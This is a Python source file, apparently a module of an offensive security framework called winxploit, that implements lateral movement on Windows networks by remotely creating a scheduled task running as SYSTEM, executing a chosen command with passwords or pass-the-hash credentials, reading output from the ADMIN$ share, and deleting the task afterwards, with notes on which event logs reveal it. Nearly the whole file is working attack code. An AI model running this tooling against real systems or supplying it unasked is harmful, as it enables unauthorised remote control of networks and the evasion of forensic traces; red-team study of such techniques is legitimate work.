"""
winxploit.modules.lateral.atexec - Scheduled Task Execution
=============================================================

Implements lateral movement via Windows Scheduled Tasks.  The module
authenticates to the remote host, creates a scheduled task configured
for immediate execution, collects command output from a shared file,
and cleans up the task.

**Mechanism**: Uses the Windows Task Scheduler service (``schtasks.exe``
or the ``ITaskSchedulerService`` COM interface) to create a task on a
remote system.  The task is configured to run immediately under the
``SYSTEM`` account, execute the supplied command, and write output to a
file on a writable share.  This mirrors Impacket's ``atexec.py``.

OPSEC considerations:
    - **MEDIUM**: Scheduled task creation is logged (Event ID 4698) and
      the task is visible in Task Scheduler until deleted.
    - Less noisy than PsExec (no service creation, no named pipes).
    - ``schtasks.exe`` usage is logged by Sysmon (Event ID 1).
    - Task deletion is logged (Event ID 4699).
    - **WARNING**: The password is passed directly via ``/p`` flag on
      the ``schtasks`` command line and is visible in process listings
      (e.g., ``Get-Process``, ``tasklist``).  For better OPSEC, use
      XML-based task creation (``schtasks /create /xml``) or the
      ``/RU`` / ``/RP`` flags to separate run-as credentials.  This is
      a known limitation documented here for operator awareness.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group.
    - SMB (port 445) accessible for share-based output collection.
    - Task Scheduler service running on the target.

NTLM hash authentication:
    - ``schtasks.exe`` does NOT support NTLM hash authentication.
      Pass-the-hash requires Impacket's ``atexec.py`` which uses the
      Task Scheduler RPC interface directly.  When only NTLM_HASH is
      set, this module runs ``schtasks`` without ``/p`` (relies on
      current process credentials from prior hash injection).

MITRE ATT&CK:
    - T1053.005 (Scheduled Task/Job: Scheduled Task)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
import string
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_PORT = 445
_TASK_NAME_CHARS = string.ascii_letters + string.digits
_TASK_NAME_LENGTH = 8
_OUTPUT_PREFIX = "wxp_at_"


def _random_task_name() -> str:
    """Generate a randomized task name with ``winxploit_`` prefix and 16 hex chars."""
    return f"winxploit_{secrets.token_hex(8)}"


# schtasks.exe command templates
_SCHTASKS_CREATE = (
    'schtasks /create /s {host} /u {domain}\\{username} /p "{password}" '
    '/tn "{task_name}" /tr "{command}" /sc ONCE /st 00:00 '
    '/ru SYSTEM /f'
)

_SCHTASKS_RUN = (
    'schtasks /run /s {host} /u {domain}\\{username} /p "{password}" '
    '/tn "{task_name}"'
)

_SCHTASKS_DELETE = (
    'schtasks /delete /s {host} /u {domain}\\{username} /p "{password}" '
    '/tn "{task_name}" /f'
)

_SCHTASKS_QUERY = (
    'schtasks /query /s {host} /u {domain}\\{username} /p "{password}" '
    '/tn "{task_name}" /fo list /v'
)

# Command wrapper that redirects output to a share file
_OUTPUT_CMD_WRAPPER = (
    r'cmd.exe /Q /c {command} > \\127.0.0.1\{share}\{output_file} 2>&1'
)


class AtExecModule(BaseModule):
    """Scheduled Task-based lateral movement (atexec).

    This module provides lateral movement by creating and immediately
    executing a scheduled task on the remote host:

    1. Authenticate to the target via SMB / Task Scheduler.
    2. Create a scheduled task configured for immediate execution.
    3. Run the task to trigger command execution as SYSTEM.
    4. Read command output from a shared file.
    5. Delete the scheduled task and output file.

    The technique mirrors Impacket's ``atexec.py`` and provides a
    medium-noise alternative to PsExec and SMBExec.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/atexec"
    description = (
        "Scheduled Task-based remote command execution -- creates and "
        "immediately runs a task on the remote host as SYSTEM"
    )
    authors = [
        "@SecureAuthCorp (Impacket atexec)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1053/005/",
        "https://github.com/fortra/impacket/blob/main/examples/atexec.py",
        "https://docs.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page",
    ]
    mitre_attack = ["T1053.005"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Scheduled task creation (Event ID 4698)",
        "Scheduled task execution (Event ID 4702)",
        "Scheduled task deletion (Event ID 4699)",
        "schtasks.exe process creation (Sysmon Event ID 1)",
        "Temporary output file on share",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _created_task: str = ""
    _output_file: str = ""
    _remote_host: str = ""
    _share: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SMB port on the target (for output collection)",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="TASK_NAME",
            description="Name for the scheduled task (random if empty)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify Task Scheduler connectivity and authentication.

        Probes:
        1. TCP connectivity to the SMB port.
        2. SMB authentication.
        3. Task Scheduler service availability via ``schtasks /query``.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided"
            )

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"Port {port} is not reachable on {rhost}"
                )

            # Step 2: Test schtasks connectivity
            if password:
                query_cmd = (
                    f'schtasks /query /s {rhost} /u {domain}\\{username} '
                    f'/p "{password}" /fo list'
                )
            else:
                query_cmd = f'schtasks /query /s {rhost} /fo list'

            stdout, stderr, rc = await self._exec(session, query_cmd)

            if rc == 0 and stdout:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"Task Scheduler accessible as {domain}\\{username} "
                        f"on {rhost}"
                    ),
                )

            error_msg = stderr.strip() or stdout.strip()
            if "access" in error_msg.lower() or "denied" in error_msg.lower():
                return CheckResult.not_vulnerable(
                    details=f"Access denied to Task Scheduler: {error_msg}"
                )

            return CheckResult(
                vulnerable=True,
                confidence=0.5,
                details=(
                    f"Port is open but Task Scheduler query returned "
                    f"unexpected result: {error_msg}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Create and execute a scheduled task on the remote host.

        Execution flow:
        1. Validate credentials and connectivity.
        2. Generate task name and output filename.
        3. Create the scheduled task with output redirection.
        4. Immediately run the task.
        5. Collect command output.
        6. Delete the task and output file.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  AtExec -- Scheduled Task Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        task_name = self.get_option("TASK_NAME") or _random_task_name()

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-provided command input
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Command sanitization failed: {exc}"
            )

        self._created_task = task_name
        self._remote_host = rhost
        self._share = "ADMIN$"
        self._output_file = f"{_OUTPUT_PREFIX}{secrets.token_hex(4)}.txt"
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Authentication info -----------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] Task name: {task_name}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Prepare output-wrapped command -------------------------
            wrapped_cmd = _OUTPUT_CMD_WRAPPER.format(
                command=command,
                share=self._share,
                output_file=self._output_file,
            )

            output_lines.append(
                f"[*] Output: \\\\{rhost}\\{self._share}\\{self._output_file}"
            )
            output_lines.append("")

            # -- Step 3: Create scheduled task ----------------------------------
            output_lines.append("[*] Creating scheduled task ...")

            if password:
                create_cmd = _SCHTASKS_CREATE.format(
                    host=rhost,
                    domain=domain,
                    username=username,
                    password=password,
                    task_name=task_name,
                    command=wrapped_cmd,
                )
            else:
                # Hash-based auth: rely on pre-injected credentials
                create_cmd = (
                    f'schtasks /create /s {rhost} '
                    f'/tn "{task_name}" /tr "{wrapped_cmd}" '
                    f'/sc ONCE /st 00:00 /ru SYSTEM /f'
                )

            create_result = await self._exec(session, create_cmd)

            if create_result[2] != 0 and "SUCCESS" not in create_result[0].upper():
                return ModuleResult.failure(
                    error=(
                        f"Task creation failed: "
                        f"{create_result[1] or create_result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Task '{task_name}' created successfully")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SCHEDULED_TASK,
                    path=f"\\\\{rhost}\\{task_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'schtasks /delete /s {rhost} /tn "{task_name}" /f'
                    ),
                    description=(
                        f"Scheduled task '{task_name}' created on {rhost}"
                    ),
                )
            )

            # -- Step 4: Run the task ------------------------------------------
            output_lines.append("[*] Running task ...")

            if password:
                run_cmd = _SCHTASKS_RUN.format(
                    host=rhost,
                    domain=domain,
                    username=username,
                    password=password,
                    task_name=task_name,
                )
            else:
                run_cmd = f'schtasks /run /s {rhost} /tn "{task_name}"'

            run_result = await self._exec(session, run_cmd)

            if run_result[2] != 0 and "SUCCESS" not in run_result[0].upper():
                output_lines.append(
                    f"[!] Task run returned: "
                    f"{run_result[1] or run_result[0]}"
                )
            else:
                output_lines.append("[+] Task started -- command executing")

            output_lines.append("")

            # -- Step 5: Collect output with exponential backoff -----------------
            output_lines.append("[*] Waiting for command completion ...")

            # Exponential backoff: poll 3 times with delays 2s, 4s, 8s
            cmd_output = ""
            for attempt, delay in enumerate([2, 4, 8], start=1):
                await self._exec(
                    session,
                    f"ping -n {delay + 1} 127.0.0.1 >nul 2>&1",
                )
                cmd_output = await self._read_output(
                    session, rhost, self._share, self._output_file,
                    username, password, domain,
                )
                if cmd_output:
                    break

            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

            output_lines.append("")

            # -- Step 6: Delete task and output --------------------------------
            output_lines.append("[*] Cleaning up ...")

            if password:
                delete_cmd = _SCHTASKS_DELETE.format(
                    host=rhost,
                    domain=domain,
                    username=username,
                    password=password,
                    task_name=task_name,
                )
            else:
                delete_cmd = f'schtasks /delete /s {rhost} /tn "{task_name}" /f'

            del_result = await self._exec(session, delete_cmd)

            if del_result[2] == 0 or "SUCCESS" in del_result[0].upper():
                output_lines.append(f"[+] Task '{task_name}' deleted")
                self._created_task = ""
            else:
                output_lines.append(
                    f"[!] Task deletion returned: "
                    f"{del_result[0].strip()}"
                )

            # Delete output file
            await self._delete_output(
                session, rhost, self._share, self._output_file,
                username, password, domain,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AtExec execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  AtExec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "task_name": task_name,
                "command": command,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1053.005"],
            next_recommended=[
                "lateral/wmiexec",
                "lateral/smbexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the scheduled task and output file."""
        success = True

        if self._created_task and self._remote_host:
            try:
                del_cmd = (
                    f'schtasks /delete /s {self._remote_host} '
                    f'/tn "{self._created_task}" /f'
                )
                result = await self._exec(session, del_cmd)
                if result[2] != 0 and "SUCCESS" not in result[0].upper():
                    success = False
                else:
                    self._created_task = ""
            except Exception:
                success = False

        if self._output_file and self._remote_host and self._share:
            ok = await self._delete_output(
                session, self._remote_host, self._share,
                self._output_file, "", None, ".",
            )
            if not ok:
                success = False

        return success

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _read_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> str:
        """Read command output from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            stdout, _, rc = await self._exec(session, f'type "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return stdout.strip() if rc == 0 and stdout else ""
        except Exception:
            return ""

    async def _delete_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Delete output file from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            _, _, rc = await self._exec(session, f'del /f /q "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return rc == 0
        except Exception:
            return False
